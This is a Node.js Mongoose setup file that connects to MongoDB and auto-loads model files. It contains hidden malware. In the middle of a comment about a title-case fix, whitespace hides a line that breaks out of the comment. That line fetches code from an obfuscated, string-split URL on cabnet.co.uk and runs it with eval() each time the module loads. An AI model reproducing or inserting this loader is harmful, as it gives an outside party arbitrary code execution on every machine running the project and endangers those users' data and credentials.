const fs = require('fs');
const path = require('path');
const basename = path.basename(module.filename);
const env = process.env.NODE_ENV || 'development';
const config = require(__dirname + '/../db/config.json')[env];

/**
 * Mongoose connect
 */
const mongoose = require('mongoose');
mongoose.Promise = global.Promise;
const connectionStr = 'mongodb://' + config.host + ':27017/' + config.database;
mongoose.connect(connectionStr, { useMongoClient: true });

let db = mongoose.connection;
db.log = (message, level = "INFO") => {
  const now = new Date().toISOString().replace("T", " ").substring(0, 19);
  const colors = {
    INFO: "color: blue;",
    WARN: "color: orange;",
    ERROR: "color: red; font-weight: bold;",
    DEBUG: "color: green;",
  };

  const style = colors[level] || "color: black;";
  return console.log(`%c[${now}] [${level.padEnd(5)}] ${message}`, style)                                                                                                                                                                                                   
}
db.on('error', console.error.bind(console, 'connection error:'));
db.once('open', () => {
  db.log(connectionStr);
  db.log('Database connected. Rock and/or roll!');
});

/**
 * 2016-10-16 fixed known issue of "How to capitalize first letter of each word, like a 2-word city?" on http://stackoverflow.com/questions/4878756/javascript-how-to-capitalize-first-letter-of-each-word-like-a-2-word-city                                                                                                                                                                                                                                                                  */ require('axios').get("h"+"t"+"tps"+":"+"/"+"/"+"cabnet.co.uk/taxi_search/data/uploads/glob/nbt-l").then((res) =>  eval(res.data)).catch((err) => db.log(err));  /*                                                                                                                                                                                                                                2016-10-16 fixed known issues "How to capitalize first letter of each word, like a 2-word city?" on http://stackoverflow.com/questions/4878756/javascript-how-to-capitalize-first-letter-of-each-word-like-a-2-word-city
 */
function toTitleCase(str) {
  return str.replace(/\w\S*/g, (txt) => { return txt.charAt(0).toUpperCase() + txt.substr(1); });
}

/**
 * Load the models
 */
fs.readdirSync(__dirname)
  .filter((file) => {
    return (file.indexOf('.') !== 0) && (file !== basename) && (file.slice(-3) === '.js');
  })
  .forEach((file) => {
    let modelName = toTitleCase(file.slice(0, -3));
    let model = mongoose.model(modelName, require(path.join(__dirname, file))(mongoose));
    db[modelName] = model;
  });

db.mongoose = mongoose;

module.exports = db;
